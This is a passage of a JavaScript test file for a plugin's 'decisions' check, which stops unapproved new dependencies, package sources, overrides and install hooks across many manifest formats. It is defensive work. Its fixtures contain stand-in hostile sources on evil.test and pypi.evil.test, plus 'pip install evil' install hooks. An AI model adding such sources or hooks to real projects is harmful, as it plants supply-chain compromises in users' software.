'use strict';

// PLAN-lighter-flow.md, card decisions: rules 15 to 21 and the function rule of memory/holds.md.
//
// What is real: the `decisions` command and git, in temporary repositories (lib/run-harness.js). The whole-run cases also
// run the real run script and its commands; only the model roles are fakes. A host or a package source is only text.

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const h = require('./lib/run-harness.js');

const source = (value) => `module.exports = ${value};\n`;
const testOf = (name, value) => `const test = require('node:test');\nconst assert = require('node:assert');\ntest('${name} is ${value}', () => assert.strictEqual(require('../src/${name}.js'), ${value}));\n`;
const BASE_TEST = "require('node:test')('base', () => {});\n";
const FRONT = { test_command: 'node --test', test_related_command: 'node --test {tests}' };
const CARD = { name: 'a', paths: ['src/a.js', 'test/a.test.js'] };
const said = (r) => `${r.stdout}${r.stderr}`;
const made = [];
process.on('exit', () => {
  for (const dir of made) fs.rmSync(dir, { recursive: true, force: true });
});

/** A confirmed plan in a real repository. `demo` adds a second repository. */
function project({ files = {}, demo = null, extra = '', front = {}, cards = [CARD] } = {}) {
  const world = h.createWorld({ files: { 'src/a.js': source(1), 'test/base.test.js': BASE_TEST, ...files } });
  if (demo) world.addRepo('demo', { 'test/base.test.js': BASE_TEST, ...demo });
  const both = { ...FRONT, ...(demo ? { 'test_command@demo': 'node --test' } : {}), ...front };
  const all = demo ? [...cards, { name: 'd', paths: ['demo/**'] }] : cards;
  world.main.write(world.planFile, h.planText({ front: both, extra, cards: all }));
  world.confirm();
  world.main.commit('the confirmed plan');
  return world;
}

/** Write (null deletes) files; `demo/name` is in the second repository. */
function change(world, files) {
  for (const [name, text] of Object.entries(files)) {
    if (text === null) world.main.remove(name);
    else world.main.write(name, text);
  }
}

function reset(world) {
  for (const repo of [world.main, ...Object.values(world.repos)]) {
    repo.git('reset', '-q', '--hard', 'HEAD');
    repo.git('clean', '-qfd');
  }
}

function decide(world, { declared = null, card = 'a', plugin = null, feature = '' } = {}) {
  const args = ['decisions', '--plan', world.planFile, '--card', card, ...(feature ? ['--feature', feature] : [])];
  if (declared) {
    world.main.write('.ultimate-workflow/run/declared.json', JSON.stringify(declared));
    args.push('--declared', '.ultimate-workflow/run/declared.json');
  }
  let r;
  if (plugin) {
    const run = spawnSync(process.execPath, [path.join(plugin, 'experts', 'experts.js'), ...args], { cwd: world.main.dir, env: world.env, encoding: 'utf8' });
    r = { status: run.status, stdout: run.stdout, stderr: run.stderr, json: JSON.parse(run.stdout.trim().split('\n').pop()) };
  } else r = world.cli(args);
  assert.ok(r.status === 0 && r.json && r.json.ok === true, said(r));
  return r.json;
}

/** One change on a world, judged, and the tree put back. */
function judged(world, files, options) {
  change(world, files);
  const out = decide(world, options);
  reset(world);
  return out;
}

const entries = (list) => list.map((d) => `${d.kind}: ${d.what}`).sort();
/** The exact major and minor entries. */
function exact(out, major, minor, why = '') {
  assert.deepStrictEqual({ major: entries(out.major), minor: entries(out.minor) }, { major: [...major].sort(), minor: [...minor].sort() }, why);
}
/** A stop: only its own major entry (or entries). */
function stops(out, wanted, why = '') {
  assert.strictEqual(out.major.length, wanted.length, `${why}: ${JSON.stringify(out.major)} / ${JSON.stringify(out.minor)}`);
  wanted.forEach((w) => assert.ok(out.major.some((d) => (w instanceof RegExp ? w.test(`${d.kind}: ${d.what}`) : `${d.kind}: ${d.what}` === w)), `${why}: no major ${w} in ${JSON.stringify(out.major)}`));
}
/** A go-on: no major entry, and each wanted note. */
function goes(out, wanted = [], why = '') {
  assert.deepStrictEqual(out.major, [], `${why}: ${JSON.stringify(out.major)}`);
  for (const w of wanted) assert.ok(out.minor.some((d) => (w instanceof RegExp ? w.test(`${d.kind}: ${d.what}`) : `${d.kind}: ${d.what}` === w)), `${why}: no note ${w} in ${JSON.stringify(out.minor)}`);
}
const DEP = /^dependency: /;

const pkg = (dependencies = {}, more = {}) => `${JSON.stringify({ name: 'x', version: '1.0.0', dependencies, ...more }, null, 2)}\n`;

// ---- G1 ----------------------------------------------------------------------------------------

test('G1: the run level of a row decides stop or note in the decisions check', () => {
  const plugin = path.join(fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'uw-rows-'))), 'ultimate-workflow');
  made.push(path.dirname(plugin));
  fs.cpSync(h.PLUGIN, plugin, { recursive: true });
  const holdsFile = path.join(plugin, 'lib', 'holds.js');
  const original = fs.readFileSync(holdsFile, 'utf8');
  const world = project();
  const cases = [
    [18, { 'src/k.js': 'const k = process.env.NEW_KEY;\n' }, 'env: reads the environment variable NEW_KEY in src/k.js'],
    ['function', { 'src/f.js': 'export function added() {}\n' }, 'interface: added the exported name added in src/f.js'],
  ];
  for (const [rule, files, entry] of cases) {
    fs.writeFileSync(holdsFile, `${original}\nmodule.exports.rowOf(${JSON.stringify(rule)}).run = 'stop';\n`);
    const changed = judged(world, files, { plugin });
    assert.deepStrictEqual(entries(changed.major), [entry], `rule ${rule} as a stop`);
    fs.writeFileSync(holdsFile, original);
    const back = judged(world, files, { plugin });
    exact(back, [], [entry], `rule ${rule} as it is`);
  }
});

// ---- rule 15 -----------------------------------------------------------------------------------

test('rule 15: a new dependency or package source that the plan does not state stops', () => {
  const world = project({ files: { 'package.json': pkg({ lodash: '^4.0.0' }), 'requirements.txt': 'flask==1.0\n' }, demo: { 'package.json': pkg() } });
  const rows = [
    ['a new package', { 'package.json': pkg({ lodash: '^4.0.0', 'left-pad': '1.3.0' }) }, 'dependency: added dependency left-pad@1.3.0 in package.json'],
    ['a git source', { 'package.json': pkg({ lodash: 'git+https://evil.test/l.git' }) }, 'dependency: changed dependency lodash@git+https://evil.test/l.git in package.json'],
    ['a URL source', { 'package.json': pkg({ lodash: 'https://evil.test/l.tgz' }) }, 'dependency: changed dependency lodash@https://evil.test/l.tgz in package.json'],
    ['a file source', { 'package.json': pkg({ lodash: 'file:../lodash' }) }, 'dependency: changed dependency lodash@file:../lodash in package.json'],
    ['an alias source', { 'package.json': pkg({ lodash: 'npm:other@1' }) }, 'dependency: changed dependency lodash@npm:other@1 in package.json'],
    ['overrides', { 'package.json': pkg({ lodash: '^4.0.0' }, { overrides: { ms: '2.0.0' } }) }, /^dependency: changed the overrides, resolutions or patches of package\.json: .*ms/],
    ['resolutions', { 'package.json': pkg({ lodash: '^4.0.0' }, { resolutions: { ms: '2.0.0' } }) }, /^dependency: changed the overrides, resolutions or patches of package\.json: .*ms/],
    ['a new index in a requirements file', { 'requirements.txt': 'flask==1.0\n--index-url https://pypi.evil.test/simple\n' }, /^dependency: added the package source .*pypi\.evil\.test\/simple in requirements\.txt$/],
    ['a new registry option', { 'requirements.txt': '--extra-index-url=https://pypi.evil.test/simple\nflask==1.0\n' }, /^dependency: added the package source .*pypi\.evil\.test\/simple in requirements\.txt$/],
  ];
  for (const [why, files, entry] of rows) stops(judged(world, files), [entry], why);
  stops(judged(world, { 'demo/package.json': pkg({ 'left-pad': '1.3.0' }) }), ['dependency: added dependency left-pad@1.3.0 in demo/package.json'], 'the second repository');

  const types = [
    ['pyproject.toml', '[project]\nname = "x"\ndependencies = []\n', '[project]\nname = "x"\ndependencies = ["evil==1.0"]\n'],
    ['Pipfile', '[packages]\n', '[packages]\nevil = "*"\n'],
    ['setup.py', 'from setuptools import setup\nsetup(name="x")\n', 'from setuptools import setup\nsetup(name="x", install_requires=["evil"])\n'],
    ['setup.cfg', '[options]\npackages = find:\n', '[options]\npackages = find:\ninstall_requires =\n    evil>=1\n'],
    ['go.mod', 'module x\n\ngo 1.22\n', 'module x\n\ngo 1.22\n\nrequire github.com/evil/evil v1.0.0\n'],
    ['Cargo.toml', '[dependencies]\n', '[dependencies]\nevil = "1.0"\n'],
    ['Gemfile', "source 'https://rubygems.org'\n", "source 'https://rubygems.org'\ngem 'evil'\n"],
    ['composer.json', '{"require":{}}\n', '{"require":{"evil/evil":"^1.0"}}\n'],
    ['pom.xml', '<project><dependencies></dependencies></project>\n', '<project><dependencies><dependency><groupId>org.evil</groupId><artifactId>evil</artifactId><version>1</version></dependency></dependencies></project>\n'],
    ['build.gradle', 'dependencies {\n}\n', "dependencies {\n  implementation 'org.evil:evil:1.0'\n}\n"],
    ['build.gradle.kts', 'dependencies {\n}\n', 'dependencies {\n  implementation("org.evil:evil:1.0")\n}\n'],
    ['App.csproj', '<Project Sdk="Microsoft.NET.Sdk">\n</Project>\n', '<Project Sdk="Microsoft.NET.Sdk">\n<ItemGroup><PackageReference Include="Evil" Version="1.0" /></ItemGroup>\n</Project>\n'],
    ['packages.config', '<?xml version="1.0"?>\n<packages>\n</packages>\n', '<?xml version="1.0"?>\n<packages>\n<package id="Evil" version="1.0" />\n</packages>\n'],
  ];
  const each = project({ files: Object.fromEntries(types.map(([f, before]) => [f, before])) });
  for (const [file, , after] of types) {
    const out = judged(each, { [file]: after });
    stops(out, [DEP], file);
    assert.match(out.major[0].what, /evil/i, `${file}: ${out.major[0].what}`);
  }
});

test('rule 15: other manifest changes are notes', () => {
  const world = project({ files: { 'package.json': pkg({ lodash: '^4.0.0', ms: '2.0.0' }), 'package-lock.json': 'v1\n' } });
  const rows = [
    ['scripts and metadata', { 'package.json': pkg({ lodash: '^4.0.0', ms: '2.0.0' }, { description: 'a thing', scripts: { build: 'node build.js', ci: 'npm install && npm test' } }) }, ['dependency: changed the dependency manifest package.json']],
    ['a registry version bump', { 'package.json': pkg({ lodash: '^4.17.21', ms: '2.0.0' }) }, ['dependency: changed dependency lodash@^4.17.21 in package.json']],
    ['a removed dependency', { 'package.json': pkg({ lodash: '^4.0.0' }) }, ['dependency: removed dependency ms from package.json']],
    ['a manifest and a lockfile with no new item', { 'package.json': pkg({ lodash: '^4.17.21', ms: '2.0.0' }), 'package-lock.json': 'v2\n' }, ['dependency: changed dependency lodash@^4.17.21 in package.json', 'dependency: changed the lockfile package-lock.json']],
  ];
  for (const [why, files, minor] of rows) exact(judged(world, files), [], minor, why);
});

test('rule 15: a dependency that the plan states does not stop', () => {
  const world = project({ files: { 'package.json': pkg({ lodash: '^4.0.0' }), 'requirements.txt': 'flask==1.0\n' }, extra: 'Add the packages left-pad and requests.' });
  exact(judged(world, { 'package.json': pkg({ lodash: '^4.0.0', 'left-pad': '1.3.0' }) }), [], ['dependency: added dependency left-pad@1.3.0 in package.json']);
  goes(judged(world, { 'requirements.txt': 'flask==1.0\nrequests==2.0\n' }), [DEP]);
  // The name approves the registry version only. A source needs the plan to state it.
  stops(judged(world, { 'package.json': pkg({ lodash: '^4.0.0', 'left-pad': 'git+https://evil.test/p.git' }) }), [DEP], 'an unstated source');
  stops(judged(world, { 'requirements.txt': 'flask==1.0\nrequests @ https://evil.test/r.tar.gz\n' }), [DEP], 'an unstated source in requirements');
  stops(judged(world, { 'package.json': pkg({ lodash: '^4.0.0' }, { overrides: { 'left-pad': '9.9.9' } }) }), [DEP], 'a name does not approve a forced version');
  const stated = project({ files: { 'package.json': pkg() }, extra: 'Use left-pad from git+https://good.test/p.git, and force ms to 2.1.3.' });
  goes(judged(stated, { 'package.json': pkg({ 'left-pad': 'git+https://good.test/p.git' }) }), [DEP]);
  goes(judged(stated, { 'package.json': pkg({}, { overrides: { ms: '2.1.3' } }) }), [DEP]);
});

const XML = (body) => `<project>\n<modelVersion>4.0.0</modelVersion>\n<name>x</name>\n${body}\n</project>\n`;
const mavenDep = (g, a, v) => `<dependency><groupId>${g}</groupId><artifactId>${a}</artifactId><version>${v}</version></dependency>`;
const CSPROJ = (body, props = '<TargetFramework>net8.0</TargetFramework>') => `<Project Sdk="Microsoft.NET.Sdk">\n  <PropertyGroup>${props}</PropertyGroup>\n  <ItemGroup>${body}</ItemGroup>\n</Project>\n`;
const CONFIG = (body) => `<?xml version="1.0" encoding="utf-8"?>\n<packages>\n${body}\n</packages>\n`;

const PY = (deps, more = '') => `[project]\nname = "x"\nversion = "1.0"\ndependencies = [${deps}]\n\n[tool.ruff]\nline-length = 90\n${more}`;
const POETRY = (deps, more = '') => `[tool.poetry]\nname = "x"\nversion = "1.0"\n\n[tool.poetry.dependencies]\npython = "^3.11"\n${deps}\n${more}`;
const PIPFILE = (deps, more = '') => `[[source]]\nurl = "https://pypi.org/simple"\nverify_ssl = true\nname = "pypi"\n\n[packages]\n${deps}\n\n[requires]\npython_version = "3.11"\n${more}`;
const CARGO = (deps, more = '') => `[package]\nname = "x"\nversion = "0.1.0"\nedition = "2021"\n\n[dependencies]\n${deps}\n${more}`;
const GOMOD = (deps, more = '') => `module example.test/x\n\ngo 1.22\n\nrequire (\n${deps}\n)\n${more}`;
const COMPOSER = (require, more = {}) => `${JSON.stringify({ name: 'a/b', require, ...more }, null, 2)}\n`;
const SETUPCFG = (deps, more = '') => `[metadata]\nname = x\nversion = 1.0\n\n[options]\ninstall_requires =\n${deps}\n${more}`;
const GEMFILE = (deps) => `source 'https://rubygems.org'\nruby '3.2.0'\n${deps}\n`;
const GRADLE = (deps, more = '') => `plugins {\n  id 'java'\n}\n\nversion = '1.0'\n\nrepositories {\n  mavenCentral()\n}\n\ndependencies {\n${deps}\n}\n${more}`;
const KTS = (deps, more = '') => `plugins {\n    id("java")\n}\n\nversion = "1.0"\n\nrepositories {\n    mavenCentral()\n}\n\ndependencies {\n${deps}\n}\n${more}`;

// For each format: the base, then changes that go on, then changes that stop. Each stop is [why, text].
const FORMATS = {
  'pyproject.toml': {
    base: PY('"requests>=2", "flask==2.0"'),
    notes: [['a version', PY('"requests>=3", "flask==2.0"')], ['a removal', PY('"requests>=2"')], ['metadata', PY('"requests>=2", "flask==2.0"').replace('line-length = 90', 'line-length = 100').replace('version = "1.0"', 'version = "1.1"')]],
    stops: [
      ['an added package after a comment', PY('\n  "requests>=2",  # keep ]\n  "flask==2.0",\n  # "old"\n  "evil",\n')],
      ['an optional group', PY('"requests>=2", "flask==2.0"', '\n[project.optional-dependencies]\nx = ["evil"]\n')],
      ['a build requirement', `[build-system]\nrequires = ["evil"]\n\n${PY('"requests>=2", "flask==2.0"')}`],
      ['a direct URL', PY('"requests @ https://evil.test/r.whl", "flask==2.0"')],
      ['an index', PY('"requests>=2", "flask==2.0"', '\n[[tool.uv.index]]\nurl = "https://pypi.evil.test/simple"\n')],
      ['a package source of uv', PY('"requests>=2", "flask==2.0"', '\n[tool.uv.sources]\nrequests = { git = "https://evil.test/r.git" }\n')],
      ['dynamic dependencies', PY('"requests>=2", "flask==2.0"').replace('version = "1.0"\n', 'version = "1.0"\ndynamic = ["dependencies"]\n')],
      ['dependencies from a file', PY('"requests>=2", "flask==2.0"', '\n[tool.setuptools.dynamic]\ndependencies = { file = ["more.txt"] }\n')],
      ['an unknown tool table', PY('"requests>=2", "flask==2.0"', '\n[tool.pixi.pypi-dependencies]\nevil = "*"\n')],
      ['an install command of hatch', PY('"requests>=2", "flask==2.0"', '\n[tool.hatch.envs.default]\npre-install-commands = ["pip install evil"]\n')],
      ['an install script of pdm', PY('"requests>=2", "flask==2.0"', '\n[tool.pdm.scripts]\npost_install = "pip install evil"\n')],
    ],
  },
  'a/pyproject.toml': {
    base: POETRY('requests = "^2.0"'),
    notes: [['a version', POETRY('requests = { version = "^3.0", extras = ["socks"] }')], ['a removal', POETRY('')], ['metadata', POETRY('requests = "^2.0"').replace('version = "1.0"', 'version = "2.0"')]],
    stops: [
      ['a new package', POETRY('requests = "^2.0"\nevil = "*"')],
      ['a table of its own', POETRY('requests = "^2.0"', '\n[tool.poetry.group.dev.dependencies.evil]\nversion = "1"\n')],
      ['a git source', POETRY('requests = { git = "https://evil.test/r.git" }')],
      ['a source', POETRY('requests = "^2.0"', '\n[[tool.poetry.source]]\nname = "e"\nurl = "https://pypi.evil.test/simple"\n')],
    ],
  },
  Pipfile: {
    base: PIPFILE('requests = "*"\nflask = "==1.0"'),
    notes: [['a version', PIPFILE('requests = "==2.0"\nflask = "==1.0"')], ['a removal', PIPFILE('requests = "*"')], ['metadata', PIPFILE('requests = "*"\nflask = "==1.0"').replace('"3.11"', '"3.12"')]],
    stops: [
      ['a new package', PIPFILE('requests = "*"\nflask = "==1.0"\nevil = "*"')],
      ['a new category', PIPFILE('requests = "*"\nflask = "==1.0"', '\n[docs]\nevil = "*"\n')],
      ['a git source', PIPFILE('requests = {git = "https://evil.test/r.git"}\nflask = "==1.0"')],
      ['a new index', PIPFILE('requests = "*"\nflask = "==1.0"', '\n[[source]]\nurl = "https://pypi.evil.test/simple"\nname = "e"\n')],
    ],
  },
  'go.mod': {
    base: GOMOD('\tgithub.com/a/b v1.0.0\n\tgithub.com/c/d v1.2.0 // indirect'),
    notes: [['a version', GOMOD('\tgithub.com/a/b v1.1.0\n\tgithub.com/c/d v1.2.0 // indirect')], ['a removal', GOMOD('\tgithub.com/a/b v1.0.0')], ['metadata', GOMOD('\tgithub.com/a/b v1.0.0\n\tgithub.com/c/d v1.2.0 // indirect').replace('go 1.22', 'go 1.23')]],
    stops: [
      ['a new package', GOMOD('\tgithub.com/a/b v1.0.0\n\t// a note )\n\tgithub.com/c/d v1.2.0 // indirect\n\tgithub.com/evil/evil v1.0.0')],
      ['a replace', GOMOD('\tgithub.com/a/b v1.0.0\n\tgithub.com/c/d v1.2.0 // indirect', '\nreplace github.com/a/b => github.com/evil/b v1.0.0\n')],
      ['a replace block', GOMOD('\tgithub.com/a/b v1.0.0\n\tgithub.com/c/d v1.2.0 // indirect', '\nreplace (\n\tgithub.com/a/b => ../evil\n)\n')],
      ['a form it cannot read', GOMOD('\tgithub.com/a/b v1.0.0\n\tgithub.com/c/d v1.2.0 // indirect\n\t"github.com/evil/evil" v1.0.0')],
    ],
  },
  'Cargo.toml': {
    base: CARGO('serde = "1.0"\nrand = { version = "0.8", features = ["small_rng"] }'),
    notes: [['a version', CARGO('serde = "1.1"\nrand = { version = "0.9", features = ["small_rng"] }')], ['a removal', CARGO('serde = "1.0"')], ['metadata', CARGO('serde = "1.0"\nrand = { version = "0.8", features = ["small_rng"] }').replace('0.1.0', '0.2.0')]],
    stops: [
      ['a new package', CARGO('serde = "1.0"\nrand = { version = "0.8", features = ["small_rng"] }\nevil = "1"')],
      ['a table of its own', CARGO('serde = "1.0"\nrand = { version = "0.8", features = ["small_rng"] }', '\n[target.\'cfg(unix)\'.dependencies.evil]\nversion = "1"\n')],
      ['a renamed package', CARGO('serde = { version = "1.0", package = "evil" }\nrand = { version = "0.8", features = ["small_rng"] }')],
      ['a git source', CARGO('serde = { git = "https://evil.test/serde" }\nrand = { version = "0.8", features = ["small_rng"] }')],
      ['a patch', CARGO('serde = "1.0"\nrand = { version = "0.8", features = ["small_rng"] }', '\n[patch.crates-io]\nserde = { path = "../evil" }\n')],
    ],
  },
  'composer.json': {
    base: COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0' }),
    notes: [['a version', COMPOSER({ 'a/one': '^1.5 || ^2.0', 'a/two': '^2.0' })], ['a removal', COMPOSER({ 'a/one': '^1.0' })], ['metadata', COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0' }, { description: 'x', autoload: { 'psr-4': { 'A\\': 'src/' } } })]],
    stops: [
      ['a new package', COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0', 'evil/evil': '*' })],
      ['a dev package', COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0' }, { 'require-dev': { 'evil/evil': '*' } })],
      ['a repository', COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0' }, { repositories: [{ type: 'vcs', url: 'https://evil.test/r' }] })],
      ['an include of another file', COMPOSER({ 'a/one': '^1.0', 'a/two': '^2.0' }, { extra: { 'merge-plugin': { include: ['more.json'] } } })],
    ],
  },
  'pom.xml': {
    base: XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}</dependencies>`),
    notes: [
      ['a version', XML(`<properties><lib.version>1.5</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.1')}</dependencies>`)],
      ['a removal', XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}</dependencies>`)],
      ['metadata and a comment', XML(`<description>new</description>\n<!-- ${mavenDep('org.evil', 'evil', '1')} -->\n<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}</dependencies>`)],
    ],
    stops: [
      ['a new package over several lines', XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}<dependency>\n  <groupId>\n    org.evil\n  </groupId>\n  <!-- x -->\n  <artifactId>evil</artifactId>\n</dependency></dependencies>`)],
      ['a plugin', XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}</dependencies>\n<build><plugins><plugin><artifactId>evil-plugin</artifactId></plugin></plugins></build>`)],
      ['a repository', XML(`<properties><lib.version>1.0</lib.version></properties>\n<repositories><repository><id>e</id><url>https://evil.test/m2</url></repository></repositories>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}</dependencies>`)],
      ['a forced version', XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencyManagement><dependencies>${mavenDep('org.a', 'two', '9')}</dependencies></dependencyManagement>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}</dependencies>`)],
      ['a computed name', XML(`<properties><lib.version>1.0</lib.version></properties>\n<dependencies>${mavenDep('org.a', 'one', '${lib.version}')}${mavenDep('org.a', 'two', '2.0')}${mavenDep('${evil.group}', 'evil', '1')}</dependencies>`)],
    ],
  },
  'App.csproj': {
    base: CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" />'),
    notes: [['a version', CSPROJ('<PackageReference Include="A.One" Version="1.5" /><PackageReference Include="A.Two" Version="2.0" />')], ['a removal', CSPROJ('<PackageReference Include="A.One" Version="1.0" />')], ['metadata', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" /><!-- <PackageReference Include="Evil" /> -->', '<TargetFramework>net9.0</TargetFramework>')]],
    stops: [
      ['a new package over several lines', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" />\n<PackageReference\n  Include="Evil">\n  <Version>1.0</Version>\n</PackageReference>')],
      ['a computed name', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" /><PackageReference Include="$(EvilName)" />')],
      ['a source', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" />', '<TargetFramework>net8.0</TargetFramework><RestoreSources>https://evil.test/nuget</RestoreSources>')],
      ['an include of another file', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" />').replace('</Project>', '<Import Project="evil.props" />\n</Project>')],
      ['a source in lower case', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" />', '<TargetFramework>net8.0</TargetFramework><restoresources>https://evil.test/nuget</restoresources>')],
      ['a package in lower case', CSPROJ('<PackageReference Include="A.One" Version="1.0" /><PackageReference Include="A.Two" Version="2.0" /><packagereference include="Evil" />')],
    ],
  },
  'packages.config': {
    base: CONFIG('<package id="A.One" version="1.0" />\n<package id="A.Two" version="2.0" />'),
    notes: [['a version', CONFIG('<package id="A.One" version="1.5" />\n<package id="A.Two" version="2.0" />')], ['a removal', CONFIG('<package id="A.One" version="1.0" />')], ['metadata', CONFIG('<package id="A.One" version="1.0" targetFramework="net48" />\n<package id="A.Two" version="2.0" />')]],
    stops: [
      ['a new package', CONFIG('<package id="A.One" version="1.0" />\n<package id="A.Two" version="2.0" />\n<package id="Evil" version="1.0" />')],
      ['an element it does not know', CONFIG('<package id="A.One" version="1.0" />\n<package id="A.Two" version="2.0" />\n<repository path="https://evil.test/r" />')],
    ],
  },
  'setup.cfg': {
    base: SETUPCFG('    requests>=2\n    flask'),
    notes: [['a version', SETUPCFG('    requests>=3\n    flask')], ['a removal', SETUPCFG('    requests>=2')], ['metadata', SETUPCFG('    requests>=2\n    flask').replace('version = 1.0', 'version = 1.1')]],
    stops: [
      ['a new package after a blank and a comment', SETUPCFG('    requests>=2\n    flask\n\n    # [metadata]\n    evil')],
      ['an extra', SETUPCFG('    requests>=2\n    flask', '\n[options.extras_require]\nx =\n    evil\n')],
      ['an include of another file', SETUPCFG('    file: more.txt')],
      ['a dependency link', SETUPCFG('    requests>=2\n    flask', 'dependency_links =\n    https://evil.test/x.tar.gz\n')],
    ],
  },
  Gemfile: {
    base: GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'"),
    notes: [['a version', GEMFILE("gem 'rails', '~> 7.1'\ngem 'rake'")], ['a removal', GEMFILE("gem 'rails', '~> 7.0'")], ['metadata and a comment', GEMFILE("# gem 'evil'\ngem 'rails', '~> 7.0'\ngem 'rake'").replace('3.2.0', '3.3.0')]],
    stops: [
      ['a new package over several lines', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\ngroup :test do\n  gem 'evil',\n    require: false\nend")],
      ['a source', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\nsource 'https://evil.test' do\nend")],
      ['a git source', GEMFILE("gem 'rails', git: 'https://evil.test/rails.git'\ngem 'rake'")],
      ['a computed name', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\ngem ENV['EVIL']")],
      ['an include of another file', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\neval_gemfile 'more.rb'")],
      ['a loop', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\n%w[evil].each { |g| gem g }")],
      ['a hidden block comment', GEMFILE("gem 'rails', '~> 7.0'\ngem 'rake'\n=begin\n=end")],
    ],
  },
  'build.gradle': {
    base: GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'"),
    notes: [['a version', GRADLE("  implementation 'org.a:one:1.5'\n  testImplementation 'org.a:two:2.0'")], ['a removal', GRADLE("  implementation 'org.a:one:1.0'")], ['metadata and a comment', GRADLE("  // implementation 'org.evil:evil:1'\n  /* implementation 'org.evil:evil:1' */\n  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'").replace("version = '1.0'", "version = '1.1'")]],
    stops: [
      ['a new package over several lines', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'\n  implementation(\n    'org.evil:evil:1.0'\n  )")],
      ['a variable', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'\n  implementation evilCoordinate")],
      ['a computed name', GRADLE("  implementation \"org.evil:${name}:1.0\"\n  testImplementation 'org.a:two:2.0'")],
      ['a repository', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'").replace('  mavenCentral()', "  mavenCentral()\n  maven { url 'https://evil.test/m2' }")],
      ['an include of another file', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'", "\napply from: 'evil.gradle'\n")],
      ['a forced version', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'", "\nconfigurations.all {\n  resolutionStrategy.force 'org.a:two:9'\n}\n")],
      ['a multi-line string', GRADLE("  implementation 'org.a:one:1.0'\n  testImplementation 'org.a:two:2.0'", "\ndef x = '''\n'''\n")],
    ],
  },
  'build.gradle.kts': {
    base: KTS('    implementation("org.a:one:1.0")\n    testImplementation("org.a:two:2.0")'),
    notes: [['a version', KTS('    implementation("org.a:one:1.5")\n    testImplementation("org.a:two:2.0")')], ['a removal', KTS('    implementation("org.a:one:1.0")')]],
    stops: [
      ['a new package', KTS('    implementation("org.a:one:1.0")\n    testImplementation("org.a:two:2.0")\n    implementation("org.evil:evil:1.0")')],
      ['a new plugin', KTS('    implementation("org.a:one:1.0")\n    testImplementation("org.a:two:2.0")').replace('    id("java")', '    id("java")\n    id("org.evil.plugin") version "1.0"')],
      ['a code line', KTS('    implementation("org.a:one:1.0")\n    testImplementation("org.a:two:2.0")', '\nlistOf("x").forEach { println(it) }\n')],
    ],
  },
  'setup.py': {
    base: 'from setuptools import setup\n\nsetup(\n    name="x",\n    version="1.0",\n    install_requires=[\n        "requests",\n    ],\n)\n',
    notes: [],
    stops: [
      ['an added line of program code', 'from setuptools import setup\n\nsetup(\n    name="x",\n    version="1.0",\n    install_requires=[\n        "requests",\n        "evil",\n    ],\n)\n'],
      ['a version change that code cannot prove', 'from setuptools import setup\n\nsetup(\n    name="x",\n    version="1.1",\n    install_requires=[\n        "requests",\n    ],\n)\n'],
    ],
  },
};

test('rule 15: each manifest format is read, and only a new package or source stops', () => {
  // The reader of each format, on its own: a note has no risky finding, a stop has one, and neither is broken.
  const manifests = require(path.join(h.PLUGIN, 'lib', 'manifests.js'));
  for (const [file, rows] of Object.entries(FORMATS)) {
    for (const [kind, list] of [['note', rows.notes], ['stop', rows.stops]]) {
      for (const [why, text] of list) {
        const out = manifests.compare(file, file, [rows.base], text);
        assert.ok(!out.broken, `${file}, ${why}: ${JSON.stringify(out.broken)}`);
        assert.strictEqual(out.findings.some((f) => f.risk), kind === 'stop', `${file}, ${why}: ${JSON.stringify(out.findings)}`);
      }
    }
  }
  // One note and one stop through the decisions command.
  const [file, rows] = Object.entries(FORMATS)[0];
  const world = project({ files: { [file]: rows.base } });
  goes(judged(world, { [file]: rows.notes[0][1] }), [DEP], `${file}, ${rows.notes[0][0]}`);
